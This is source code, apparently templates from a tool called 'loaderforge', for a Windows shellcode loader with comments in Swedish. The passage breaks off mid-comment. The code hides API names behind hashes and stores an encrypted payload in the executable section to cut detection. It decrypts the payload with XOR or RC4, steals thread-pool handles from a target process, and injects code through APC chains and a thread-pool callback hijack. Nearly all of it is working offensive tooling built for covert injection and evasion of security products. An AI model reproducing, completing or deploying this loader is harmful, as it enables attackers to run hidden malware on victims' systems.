// (PEB-walk + export-tabell-walk) — inga plaintext-API-namn i koden.

#ifndef LOADER_API_H
#define LOADER_API_H

#include <windows.h>
#include <tlhelp32.h>

// ---------------------------------------------------------------------------
// Egna NT-typedefs som winnt.h saknar i user mode (winternl.h undviks)
// ---------------------------------------------------------------------------
typedef VOID (NTAPI *LT_PS_APC_ROUTINE)(PVOID ApcArgument1, PVOID ApcArgument2, PVOID ApcArgument3);
typedef ULONG LT_EVENT_TYPE;

// Pseudo-handles + NT-konstanter som SDK-headern saknar i user mode
#define LT_NtCurrentProcess()               ((HANDLE)(LONG_PTR)-1)
#define LT_NtCurrentThread()                ((HANDLE)(LONG_PTR)-2)
#define LT_OBJ_CASE_INSENSITIVE             ((ULONG)0x00000040L)
#define LT_EVENT_SYNCHRONIZATION_EVENT      ((LT_EVENT_TYPE)1)
#define LT_FILE_CREATE                      ((ULONG)0x00000002L)
#define LT_FILE_PIPE_BYTE_STREAM_TYPE       ((ULONG)0)
#define LT_FILE_PIPE_BYTE_STREAM_MODE       ((ULONG)0)
#define LT_FILE_PIPE_QUEUE_OPERATION        ((ULONG)0)

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS                   ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)               (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef STATUS_TIMEOUT
#define STATUS_TIMEOUT                   ((NTSTATUS)0x00000102L)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH      ((NTSTATUS)0xC0000004L)
#endif

// ---------------------------------------------------------------------------
// NT-typminiminimalistik (winternl.h undviks medvetet; layouter = x64 Win10/11)
// ---------------------------------------------------------------------------

typedef struct _UNICODE_STRING {
    USHORT          Length;             // bytes (utan avslutande null)
    USHORT          MaximumLength;
    PWSTR           Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
    ULONG           Length;
    HANDLE          RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG           Attributes;
    PVOID           SecurityDescriptor;
    PVOID           SecurityQualityOfService;
} OBJECT_ATTRIBUTES, *POBJECT_ATTRIBUTES;

typedef struct _CLIENT_ID {
    PVOID           UniqueProcess;
    PVOID           UniqueThread;
} CLIENT_ID, *PCLIENT_ID;

typedef struct _IO_STATUS_BLOCK {
    union {
        NTSTATUS    Status;
        PVOID       Pointer;
    } u;
    ULONG_PTR       Information;
} IO_STATUS_BLOCK, *PIO_STATUS_BLOCK;

typedef ULONG SYSTEM_INFORMATION_CLASS;
typedef ULONG THREADINFOCLASS;
typedef ULONG OBJECT_INFORMATION_CLASS;

// Klassvärden (speglar referensens Structures.h-enum)
#define LT_SystemExtendedHandleInformation     ((SYSTEM_INFORMATION_CLASS)0x40)
#define LT_SystemProcessInformation            ((SYSTEM_INFORMATION_CLASS)5)
#define LT_ObjectTypesInformation              ((OBJECT_INFORMATION_CLASS)3)
#define LT_ThreadBasicInformation              ((THREADINFOCLASS)0x00)
#define LT_ThreadQuerySetWin32StartAddress     ((THREADINFOCLASS)0x09)
#define LT_ThreadNameInformation               ((THREADINFOCLASS)38)
#define LT_WorkerFactoryBasicInformation       ((ULONG)7)

// Speglar InitializeObjectAttributes
#define LT_INIT_OBJ_ATTR(pObjAttr, pName, uAttributes, hRoot)          \
    do {                                                               \
        (pObjAttr)->Length = sizeof(OBJECT_ATTRIBUTES);                \
        (pObjAttr)->RootDirectory = (hRoot);                           \
        (pObjAttr)->ObjectName = (pName);                              \
        (pObjAttr)->Attributes = (uAttributes);                        \
        (pObjAttr)->SecurityDescriptor = NULL;                         \
        (pObjAttr)->SecurityQualityOfService = NULL;                   \
    } while (0)

// ---------------------------------------------------------------------------
// Hash-implementationens prototyper; implementationen (ror13 eller CRC-32B)
// sätts in av builder i api.c och matchar hasher.py
// ---------------------------------------------------------------------------
UINT32 HashStringA(IN PCHAR pszString);
UINT32 HashBytesIW(IN PWCHAR pwszString, IN SIZE_T cchLen);

// ---------------------------------------------------------------------------
// Hash-konstanter, genererade av loaderforge.hasher.
// Modulnamn: case-insensitiva; API-namn: case-sensitiva (exporttabellen).
// ---------------------------------------------------------------------------
{{HASH_DEFINES}}

// ---------------------------------------------------------------------------
// Funktionspekartyper (NT-funktionerna saknar SDK-prototyper i user mode)
// ---------------------------------------------------------------------------
typedef NTSTATUS (NTAPI *fn_NtOpenProcess)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS (NTAPI *fn_NtOpenThread)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS (NTAPI *fn_NtClose)(HANDLE);
typedef NTSTATUS (NTAPI *fn_NtQuerySystemInformation)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *fn_NtQueryObject)(HANDLE, OBJECT_INFORMATION_CLASS, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *fn_NtQueryInformationThread)(HANDLE, THREADINFOCLASS, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *fn_NtQueryInformationWorkerFactory)(HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *fn_NtDuplicateObject)(HANDLE, HANDLE, HANDLE, PHANDLE, ACCESS_MASK, ULONG, ULONG);
typedef NTSTATUS (NTAPI *fn_NtReadVirtualMemory)(HANDLE, PVOID, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *fn_NtQueueApcThread)(HANDLE, LT_PS_APC_ROUTINE, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI *fn_NtAlertThread)(HANDLE);
typedef NTSTATUS (NTAPI *fn_NtSetInformationThread)(HANDLE, THREADINFOCLASS, PVOID, ULONG);
typedef NTSTATUS (NTAPI *fn_NtCreateEvent)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, LT_EVENT_TYPE, BOOLEAN);
typedef NTSTATUS (NTAPI *fn_NtWaitForSingleObject)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *fn_NtSetIoCompletion)(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);
typedef NTSTATUS (NTAPI *fn_NtCreateNamedPipeFile)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PIO_STATUS_BLOCK, ULONG, ULONG, ULONG, ULONG, ULONG, ULONG, ULONG, ULONG, ULONG, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI *fn_NtAlpcCreatePort)(PHANDLE, POBJECT_ATTRIBUTES, PVOID);
typedef NTSTATUS (NTAPI *fn_NtCreateJobObject)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES);
typedef VOID (NTAPI *fn_RtlFillMemory)(PVOID, SIZE_T, UCHAR);
typedef VOID (NTAPI *fn_RtlMoveMemory)(PVOID, const VOID*, SIZE_T);
typedef VOID (NTAPI *fn_RtlInitUnicodeString)(PUNICODE_STRING, PCWSTR);
typedef NTSTATUS (NTAPI *fn_TpAllocIoCompletion)(PTP_IO*, HANDLE, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI *fn_TpAllocAlpcCompletion)(PVOID*, HANDLE, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI *fn_TpAllocJobNotification)(PVOID*, HANDLE, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI *fn_TpReleaseIoCompletion)(PTP_IO);
typedef NTSTATUS (NTAPI *fn_TpReleaseAlpcCompletion)(PVOID);
typedef NTSTATUS (NTAPI *fn_TpReleaseJobNotification)(PVOID);
typedef HANDLE (WINAPI *fn_CreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL (WINAPI *fn_Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *fn_Process32NextW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *fn_CreateProcessW)(LPCWSTR, LPWSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);
typedef VOID (WINAPI *fn_Sleep)(DWORD);
typedef HRESULT (WINAPI *fn_GetThreadDescription)(HANDLE, PWSTR*);
typedef HANDLE (WINAPI *fn_GetProcessHeap)(VOID);
typedef PVOID (NTAPI *fn_RtlAllocateHeap)(PVOID, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI *fn_RtlFreeHeap)(PVOID, ULONG, PVOID);
typedef LPVOID (WINAPI *fn_VirtualAllocEx)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL (WINAPI *fn_VirtualProtectEx)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD);
typedef BOOL (WINAPI *fn_VirtualFreeEx)(HANDLE, LPVOID, SIZE_T, DWORD);

// ---------------------------------------------------------------------------
// API-tabellen: alla funktioner loadern anropar, lösta via hash
// ---------------------------------------------------------------------------
typedef struct _API_IMPORTS {
    // ntdll: process/tråd/handle
    fn_NtOpenProcess                    pNtOpenProcess;
    fn_NtOpenThread                     pNtOpenThread;
    fn_NtClose                          pNtClose;
    fn_NtDuplicateObject                pNtDuplicateObject;
    // ntdll: systeminformation
    fn_NtQuerySystemInformation         pNtQuerySystemInformation;
    fn_NtQueryObject                    pNtQueryObject;
    fn_NtQueryInformationThread         pNtQueryInformationThread;
    fn_NtQueryInformationWorkerFactory  pNtQueryInformationWorkerFactory;
    // ntdll: minne + APC-kedjor (Thread Name-Calling)
    fn_NtReadVirtualMemory              pNtReadVirtualMemory;
    fn_NtQueueApcThread                 pNtQueueApcThread;
    fn_NtAlertThread                    pNtAlertThread;
    fn_NtSetInformationThread           pNtSetInformationThread;
    // ntdll: synkronisering + TP_DIRECT-triggern
    fn_NtCreateEvent                    pNtCreateEvent;
    fn_NtWaitForSingleObject            pNtWaitForSingleObject;
    fn_NtSetIoCompletion                pNtSetIoCompletion;
    // ntdll: engångsobjekt för VFuncs-probing
    fn_NtCreateNamedPipeFile            pNtCreateNamedPipeFile;
    fn_NtAlpcCreatePort                 pNtAlpcCreatePort;
    fn_NtCreateJobObject                pNtCreateJobObject;
    // ntdll: Rtl-hjalpare (anvands aven som APC-rutiner)
    fn_RtlFillMemory                    pRtlFillMemory;
    fn_RtlMoveMemory                    pRtlMoveMemory;
    fn_RtlInitUnicodeString             pRtlInitUnicodeString;
    // ntdll: heap — HeapAlloc/HeapFree ar forwarders i kernel32 (se README),
    // sa vi anvdndar RtlAllocateHeap/RtlFreeHeap direkt (identiska signaturer)
    fn_RtlAllocateHeap                  pRtlAllocateHeap;
    fn_RtlFreeHeap                      pRtlFreeHeap;
    // ntdll: Tp*-allokatorer för VFuncs-probing
    fn_TpAllocIoCompletion              pTpAllocIoCompletion;
    fn_TpAllocAlpcCompletion            pTpAllocAlpcCompletion;
    fn_TpAllocJobNotification           pTpAllocJobNotification;
    fn_TpReleaseIoCompletion            pTpReleaseIoCompletion;
    fn_TpReleaseAlpcCompletion          pTpReleaseAlpcCompletion;
    fn_TpReleaseJobNotification         pTpReleaseJobNotification;
    // kernel32: process-enumeration
    fn_CreateToolhelp32Snapshot         pCreateToolhelp32Snapshot;
    fn_Process32FirstW                  pProcess32FirstW;
    fn_Process32NextW                   pProcess32NextW;
    // kernel32: spawn av target + retry-paus (fallback när target inte kör)
    fn_CreateProcessW                   pCreateProcessW;
    fn_Sleep                            pSleep;
    // kernel32: heap-handle till RtlAllocateHeap/RtlFreeHeap (ntdll)
    fn_GetProcessHeap                   pGetProcessHeap;
    // kernelbase: TNC APC-rutin (kernel32:en ar en api-set-forwarder)
    fn_GetThreadDescription             pGetThreadDescription;
    // kernel32: fjärrminne — RW -> RX (ingen RWX)
    fn_VirtualAllocEx                   pVirtualAllocEx;
    fn_VirtualProtectEx                 pVirtualProtectEx;
    fn_VirtualFreeEx                    pVirtualFreeEx;
} API_IMPORTS, *PAPI_IMPORTS;

extern API_IMPORTS g_Api;

// Per-kind Tpp*CleanupGroupMemberVFuncs-tabeller, probade vid runtime
// (bygg-specifika; se ProbeTppVFuncs i api.c)
extern PVOID g_pTppIopVFuncs;
extern PVOID g_pTppAlpcpVFuncs;
extern PVOID g_pTppJobpVFuncs;

BOOL ResolveApi(VOID);
BOOL ProbeTppVFuncs(VOID);

#endif // LOADER_API_H
"""

TEMPLATES["payload.c"] = r"""// loaderforge-genererad loader — payload.c
// Krypterad payload ({{CIPHER_NAME}} av loaderforge) allokeras i .text via
// __declspec(allocate(".text")); nyckeln är vanlig const -> .rdata.

#include "payload.h"

// Krypterad payload — {{PAYLOAD_LEN}} bytes i .text-sektionen.
__declspec(allocate(".text")) const unsigned char g_EncryptedPayload[{{PAYLOAD_LEN}}] =
{
{{PAYLOAD_BYTES}}
};

// Nyckel som vanlig const -> kompilatorn placerar den i .rdata.
const unsigned char g_PayloadKey[{{KEY_LEN}}] =
{
{{KEY_BYTES}}
};

const unsigned long g_PayloadLen = {{PAYLOAD_LEN}};
"""

TEMPLATES["payload.h"] = r"""// loaderforge-genererad loader — payload.h
// Krypterad payload bor i .text-sektionen (statisk detektions-förbättring:
// payloadbytes ligger i en execute-sektion istället för RW-data).

#ifndef LOADER_PAYLOAD_H
#define LOADER_PAYLOAD_H

#include <windows.h>

// Få att data i denna fil allokeras i .text (read + execute).
// C4325 (attribut för standardsektion ignorerade) tystas lokalt: .text finns
// redan med rätt attribut; allocate() placerar datan i den ändå.
#pragma warning(push)
#pragma warning(disable: 4325)
#pragma section(".text", read, execute)
#pragma warning(pop)

extern const unsigned char g_EncryptedPayload[{{PAYLOAD_LEN}}];
extern const unsigned char g_PayloadKey[{{KEY_LEN}}];
extern const unsigned long g_PayloadLen;

#endif // LOADER_PAYLOAD_H
"""

TEMPLATES["crypto.c"] = r"""// loaderforge-genererad loader — crypto.c
// Runtime-dekryptering av payloaden från .text. Builder sätter in exakt en
// rutin ({{CIPHER_NAME}}) vid platshållaren nedan — ingen runtime-gren,
// ingen död kod.

#include "crypto.h"

// >>> IMPL:xor
// Rolling XOR — spårbar till kontraktet i Xor/loader_test.py: b ^ key,
// generaliserat till flerbyte-nyckel via nyckelupprepning (data[i] ^ key[i % len(key)]).
VOID DecryptXor(
    IN  const BYTE* pbEncrypted,
    IN  SIZE_T      cbLen,
    IN  const BYTE* pbKey,
    IN  SIZE_T      cbKeyLen,
    OUT BYTE*       pbOut
)
{
    SIZE_T i;

    for (i = 0; i < cbLen; i++)
        pbOut[i] = pbEncrypted[i] ^ pbKey[i % cbKeyLen];
}
// <<< IMPL:xor

// >>> IMPL:rc4
// RC4 (KSA + PRGA), ren implementation utan CRT/lib — identisk bytes för
// byte med Python-sidans loaderforge.crypto.rc4.
VOID DecryptRc4(
    IN  const BYTE* pbEncrypted,
    IN  SIZE_T      cbLen,
    IN  const BYTE* pbKey,
    IN  SIZE_T      cbKeyLen,
    OUT BYTE*       pbOut
)
{
    BYTE  S[256];
    BYTE  tmp;
    BYTE  j = 0;
    SIZE_T i;
    SIZE_T n;

    // KSA: initiera och perturbera S-boxen med nyckeln
    for (i = 0; i < 256; i++)
        S[i] = (BYTE)i;

    for (i = 0; i < 256; i++)
    {
        j = (BYTE)(j + S[i] + pbKey[i % cbKeyLen]);
        tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }

    // PRGA: generera keystream-byte för byte och XOR:a ut payloaden
    i = 0;
    j = 0;
    for (n = 0; n < cbLen; n++)
    {
        i = (BYTE)(i + 1);
        j = (BYTE)(j + S[i]);
        tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        pbOut[n] = pbEncrypted[n] ^ S[(BYTE)(S[i] + S[j])];
    }
}
// <<< IMPL:rc4

{{CRYPTO_IMPL}}
"""

TEMPLATES["crypto.h"] = r"""// loaderforge-genererad loader — crypto.h
// Dekrypteringsrutinen för valt chiffer ({{CIPHER_NAME}}).
// Python-sidan (loaderforge.crypto) och C-sidan måste producera identiska
// bytes — verifieras via roundtrip i verktygets verifiering.

#ifndef LOADER_CRYPTO_H
#define LOADER_CRYPTO_H

#include <windows.h>

VOID {{CIPHER_DECRYPT_FN}}(
    IN  const BYTE* pbEncrypted,
    IN  SIZE_T      cbLen,
    IN  const BYTE* pbKey,
    IN  SIZE_T      cbKeyLen,
    OUT BYTE*       pbOut
);

#endif // LOADER_CRYPTO_H
"""

TEMPLATES["inject.c"] = r"""// loaderforge-genererad loader — inject.c
// Tekniker (modulariserat ur WhisperLoader-referensens Main.c):
//
//   Thread Name-Calling: payload levereras i chunker (<= MAX_THREAD_NAME_LEN)
//   via trådnamnet på en parkad TPP-worker, dragna in i target genom
//   APC-kedjor (RtlFillMemory -> GetThreadDescription -> NtSetEvent ->
//   RtlMoveMemory) mot en TEB-scratchslot.
//
//   TP_DIRECT.Callback-hijack: stulen TpWorkerFactory-handle ger TP_POOL:ens
//   VA (NtQueryInformationWorkerFactory); PoolObjectList walkas för att hitta
//   TP_IO/TP_ALPC/TP_JOB; TP_DIRECT.Callback pekas om till en restore-stubb
//   (som återställer originalet och faller vidare in i payloaden); ett
//   kompletteringspaket utlöses med NtSetIoCompletion.

#include "inject.h"
#include <tlhelp32.h>

// ---------------------------------------------------------------------------
// NT-strukturer (används endast här; layouter x64)
// ---------------------------------------------------------------------------
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER   Timeout;
    LARGE_INTEGER   RetryTimeout;
    LARGE_INTEGER   IdleTimeout;
    BOOLEAN         Paused;
    BOOLEAN         TimerSet;
    BOOLEAN         QueuedToExWorker;
    BOOLEAN         MayCreate;
    BOOLEAN         CreateInProgress;
    BOOLEAN         InsertedIntoQueue;
    BOOLEAN         Shutdown;
    ULONG           BindingCount;
    ULONG           ThreadMinimum;
    ULONG           ThreadMaximum;
    ULONG           PendingWorkerCount;
    ULONG           WaitingWorkerCount;
    ULONG           TotalWorkerCount;
    ULONG           ReleaseCount;
    LONGLONG        InfiniteWaitGoal;
    PVOID           StartRoutine;       // ntdll!TppWorkerThread för en TPP-worker
    PVOID           StartParameter;     // targetens _TP_POOL
    HANDLE          ProcessId;
    SIZE_T          StackReserve;
    SIZE_T          StackCommit;
    NTSTATUS        LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION, *PWORKER_FACTORY_BASIC_INFORMATION;

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX {
    PVOID       Object;
    ULONG_PTR   UniqueProcessId;
    ULONG_PTR   HandleValue;
    ULONG       GrantedAccess;
    USHORT      CreatorBackTraceIndex;
    USHORT      ObjectTypeIndex;
    ULONG       HandleAttributes;
    ULONG       Reserved;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX, *PSYSTEM_HANDLE_TABLE_ENTRY_INFO_EX;

typedef struct _SYSTEM_HANDLE_INFORMATION_EX {
    ULONG_PTR   NumberOfHandles;
    ULONG_PTR   Reserved;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX Handles[1];
} SYSTEM_HANDLE_INFORMATION_EX, *PSYSTEM_HANDLE_INFORMATION_EX;

typedef struct _THREAD_BASIC_INFORMATION {
    NTSTATUS    ExitStatus;
    PVOID       TebBaseAddress;
    CLIENT_ID   ClientId;
    ULONG_PTR   AffinityMask;
    LONG        Priority;
    LONG        BasePriority;
} THREAD_BASIC_INFORMATION, *PTHREAD_BASIC_INFORMATION;

// SystemProcessInformation (klass 5) — minimala x64-layouter (speglar
// referensens Structures.h); ThreadInfos borjar pa +0x100.
#define LT_SPI_THREADS_OFFSET              0x100
#define LT_ThreadStateWaiting              5
#define LT_WaitReasonWrQueue               15

typedef struct _LT_SYSTEM_THREAD_INFORMATION {
    LARGE_INTEGER   KernelTime;
    LARGE_INTEGER   UserTime;
    LARGE_INTEGER   CreateTime;
    ULONG           WaitTime;
    PVOID           StartAddress;
    CLIENT_ID       ClientId;
    LONG            Priority;
    LONG            BasePriority;
    ULONG           ContextSwitches;
    ULONG           ThreadState;
    ULONG           WaitReason;
} LT_SYSTEM_THREAD_INFORMATION, *PLT_SYSTEM_THREAD_INFORMATION;

// ---------------------------------------------------------------------------
// Restore-stubb + emitterare
// ---------------------------------------------------------------------------
static CONST UCHAR g_RestoreStubTemplate[RESTORE_STUB_SIZE] =
{
    // [+0x00] dataslot: pOriginalCallback (patchas av EmitRestoreStub)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    // [+0x08] push rax
    0x50,
    // [+0x09] push rcx
    0x51,
    // [+0x0A] lea rax, [rip - 0x11]                ; rax = &dataslot
    0x48, 0x8D, 0x05, 0xEF, 0xFF, 0xFF, 0xFF,
    // [+0x11] mov rax, [rax]                       ; rax = ursprungligt Callback
    0x48, 0x8B, 0x00,
    // [+0x14] mov rcx, imm64                       ; rcx = &TP_DIRECT.Callback
    0x48, 0xB9, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    // [+0x1E] mov [rcx], rax                       ; *(&TP_DIRECT.Callback) = original
    0x48, 0x89, 0x01,
    // [+0x21] pop rcx
    0x59,
    // [+0x22] pop rax                              ; payload faller in här
    0x58
};

VOID EmitRestoreStub(OUT PBYTE pStub, IN PVOID pOriginalCallback, IN PVOID pTpDirectCallbackVA)
{
    g_Api.pRtlMoveMemory(pStub, g_RestoreStubTemplate, RESTORE_STUB_SIZE);
    *(ULONGLONG*)(pStub + RESTORE_STUB_DATA_OFFSET)  = (ULONGLONG)(ULONG_PTR)pOriginalCallback;
    *(ULONGLONG*)(pStub + RESTORE_STUB_IMM64_OFFSET) = (ULONGLONG)(ULONG_PTR)pTpDirectCallbackVA;
}

// ---------------------------------------------------------------------------
// Småhjälpare
// ---------------------------------------------------------------------------
static PVOID AllocHeap(IN SIZE_T cbSize)
{
    return g_Api.pRtlAllocateHeap(g_Api.pGetProcessHeap(), HEAP_ZERO_MEMORY, cbSize);
}

static VOID FreeHeap(IN PVOID pMem)
{
    if (pMem)
        g_Api.pRtlFreeHeap(g_Api.pGetProcessHeap(), 0, pMem);
}

// NtQuerySystemInformation-toruskörning: väx bufferten tillar den passar;
// *puBytes far de faktiskt anvanda bufferbytes (for stegberakning)
static BOOL RunNtQuerySystemInformation(IN SYSTEM_INFORMATION_CLASS InfoClass,
                                        OUT PVOID* ppBuffer, OUT ULONG* puBytes)
{
    PVOID    pBuffer = NULL;
    ULONG    uSize   = 0;
    NTSTATUS ntStatus;

    *ppBuffer = NULL;
    *puBytes  = 0;

    ntStatus = g_Api.pNtQuerySystemInformation(InfoClass, NULL, 0, &uSize);
    if (!NT_SUCCESS(ntStatus) && ntStatus != STATUS_INFO_LENGTH_MISMATCH)
        return FALSE;

    pBuffer = AllocHeap(uSize ? uSize : 0x1000);
    if (!pBuffer)
        return FALSE;

    for (;;)
    {
        ntStatus = g_Api.pNtQuerySystemInformation(InfoClass, pBuffer, uSize, &uSize);
        if (ntStatus != STATUS_INFO_LENGTH_MISMATCH)
            break;

        FreeHeap(pBuffer);
        uSize *= 2;
        pBuffer = AllocHeap(uSize);
        if (!pBuffer)
            return FALSE;
    }

    if (!NT_SUCCESS(ntStatus))
    {
        FreeHeap(pBuffer);
        return FALSE;
    }

    *ppBuffer = pBuffer;
    *puBytes  = uSize;
    return TRUE;
}

// ---------------------------------------------------------------------------
// Handle-stöld: duplicera första handlen av given typ ur target-processen
// (TpWorkerFactory ger TP_POOL:ens VA; IoCompletion ger triggern).
//
// Postformatet fran NtQuerySystemInformation(SystemExtendedHandleInformation)
// ar build-beroende: klassisk x64-post = 40 bytes (objektpekar + pid + handle),
// medan Win11 24H2+ returnerar en komprimerad 20-bytes-post utan objektpekare.
// Stegstorleken beraknas ur bufferstorleken och falt-offsets valjs darefter —
// det ar därför vi INTE hardkodar 0x23/0x28 som referensen gor.
// ---------------------------------------------------------------------------
static HANDLE StealHandleOfIndexType(IN PSYSTEM_HANDLE_INFORMATION_EX pHandles,
                                     IN ULONG uBufferBytes,
                                     IN DWORD dwTargetPid, IN HANDLE hProcess,
                                     IN USHORT usTypeIndex)
{
    HANDLE    hStolen = NULL;
    ULONG     uStride = 40;
    ULONG_PTR i;

    if (!pHandles || !hProcess || !dwTargetPid || !pHandles->NumberOfHandles)
        return NULL;

    uStride = 40;
    if (pHandles->NumberOfHandles)
    {
        // 24H2+: 8-byte-huvud + 24-byte-poster; klassiskt: 16 + 40.
        ULONG uN = (ULONG)pHandles->NumberOfHandles;

        if ((uBufferBytes - 8) / uN * uN + 8 == uBufferBytes &&
            (uBufferBytes - 8) / uN >= 20)
            uStride = (uBufferBytes - 8) / uN;
        else if ((uBufferBytes - 16) / uN * uN + 16 == uBufferBytes &&
                 (uBufferBytes - 16) / uN >= 32)
            uStride = (uBufferBytes - 16) / uN;
    }

    for (i = 0; i < pHandles->NumberOfHandles; i++)
    {
        PBYTE     pEntry  = (PBYTE)pHandles->Handles + i * uStride;
        ULONG     uPid;
        USHORT    usIdx;
        ULONG_PTR uHandle;

        if (uStride >= 32)
        {
            // Klassisk 40-bytes-post
            uPid    = *(ULONG*)(pEntry + 8);
            usIdx   = *(USHORT*)(pEntry + 0x1E);
            uHandle = *(ULONG_PTR*)(pEntry + 0x10);
        }
        else
        {
            // 24H2+ 24-byte-post: pid@+0x00, typ@+0x04, handleindex@+0x06
            // (handlevarde = index * 4); GrantedAccess ligger vid +0x10.
            uPid    = *(ULONG*)(pEntry + 0);
            usIdx   = *(USHORT*)(pEntry + 4);
            uHandle = (ULONG_PTR)(*(USHORT*)(pEntry + 6)) * sizeof(ULONG);
        }

        if (uPid != dwTargetPid || usIdx != usTypeIndex)
            continue;

        if (NT_SUCCESS(g_Api.pNtDuplicateObject(hProcess,
                (HANDLE)(ULONG_PTR)uHandle,
                LT_NtCurrentProcess(), &hStolen, 0, 0, DUPLICATE_SAME_ACCESS)) && hStolen)
            return hStolen;

        hStolen = NULL;
    }

    return NULL;
}

// ---------------------------------------------------------------------------
// TP_POOL:ens VA + TppWorkerThread-identitet ur TpWorkerFactory-handlen
// ---------------------------------------------------------------------------
static BOOL QueryWorkerFactoryStartParameter(IN HANDLE hFactory,
                                             OUT PVOID* ppTpPoolVA, OUT PVOID* ppStartRoutine)
{
    WORKER_FACTORY_BASIC_INFORMATION Info = { 0 };
    ULONG uReturned = 0;

    if (!NT_SUCCESS(g_Api.pNtQueryInformationWorkerFactory(hFactory,
            LT_WorkerFactoryBasicInformation, &Info, (ULONG)sizeof(Info), &uReturned)))
        return FALSE;

    *ppTpPoolVA     = Info.StartParameter;
    *ppStartRoutine = Info.StartRoutine;
    return Info.StartParameter != NULL;
}

// Bevisa att tråden är en riktig TPP-worker (Win32StartAddress == ntdll!TppWorkerThread)
static BOOL IsThreadTppWorker(IN HANDLE hThread, IN PVOID pExpectedStartRoutine)
{
    PVOID pStart     = NULL;
    ULONG uReturned  = 0;

    if (!NT_SUCCESS(g_Api.pNtQueryInformationThread(hThread,
            LT_ThreadQuerySetWin32StartAddress, &pStart, (ULONG)sizeof(pStart), &uReturned)) ||
        uReturned != sizeof(pStart))
        return FALSE;

    return pStart == pExpectedStartRoutine;
}

// ---------------------------------------------------------------------------
// Target-process hittas på namn (Toolhelp32Snapshot, hash-resolvat)
// ---------------------------------------------------------------------------
static BOOL NamesEqualIW(IN PCWSTR pwszA, IN PCWSTR pwszB)
{
    while (*pwszA && *pwszB)
    {
        WCHAR a = *pwszA;
        WCHAR b = *pwszB;

        if (a >= L'A' && a <= L'Z') a += 0x20;
        if (b >= L'A' && b <= L'Z') b += 0x20;
        if (a != b)
            return FALSE;

        pwszA++;
        pwszB++;
    }
    return *pwszA == *pwszB;
}

// ---------------------------------------------------------------------------
// Objekttypindex resolv by-namn: NtQueryObject(ObjectTypesInformation)
// returnerar [ULONG antal][OBJECT_TYPE_INFORMATION-poster ...], varje post =
// UNICODE_STRING TypeName + 12 ULONG-statistik (64 bytes) med namnet inline.
// Postens 0-baserade position i genomloopningen ar handletabellens
// ObjectTypeIndex. Detta ersatter referensens hardkoda 0x23/0x28 som
// bara galler vissa Win10/11-byggen.
// ---------------------------------------------------------------------------
static BOOL ResolveTypeIndexByName(IN PCWSTR pwszTypeName, OUT USHORT* pusIndex)
{
    ULONG  uNeed = 0;
    NTSTATUS ntStatus;
    PVOID  pBuffer = NULL;
    PUCHAR pEntry;
    PUCHAR pEnd;
    ULONG  uPos = 0;

    *pusIndex = 0;

    // Sizing-anropet returnerar STATUS_INFO_LENGTH_MISMATCH (forvantat);
    // forsta need kan vara liten (bara huvudet) — vax tills det passar.
    ntStatus = g_Api.pNtQueryObject(NULL, LT_ObjectTypesInformation, NULL, 0, &uNeed);
    if (!uNeed || (!NT_SUCCESS(ntStatus) && ntStatus != STATUS_INFO_LENGTH_MISMATCH))
        return FALSE;

    for (;;)
    {
        pBuffer = AllocHeap(uNeed);
        if (!pBuffer)
            return FALSE;

        ntStatus = g_Api.pNtQueryObject(NULL, LT_ObjectTypesInformation, pBuffer, uNeed, &uNeed);
        if (ntStatus != STATUS_INFO_LENGTH_MISMATCH)
            break;

        FreeHeap(pBuffer);
        uNeed *= 2;
    }

    if (!NT_SUCCESS(ntStatus))
    {
        FreeHeap(pBuffer);
        return FALSE;
    }

    // Buffert: [ULONG NumberOfTypes][pad][poster ...]. Poster ar 8-alignade
    // med VARIABEL storlek (namnpoolen ligger inline), sa exakt stegmatte
    // ar omoglig — istallet skannar vi 8-byte-steg och godkanner kandidater
    // som ser ut som en post: UNICODE_STRING med jamn Length >= 6,
    // MaximumLength >= Length, Buffer pekare inne i bufferten och
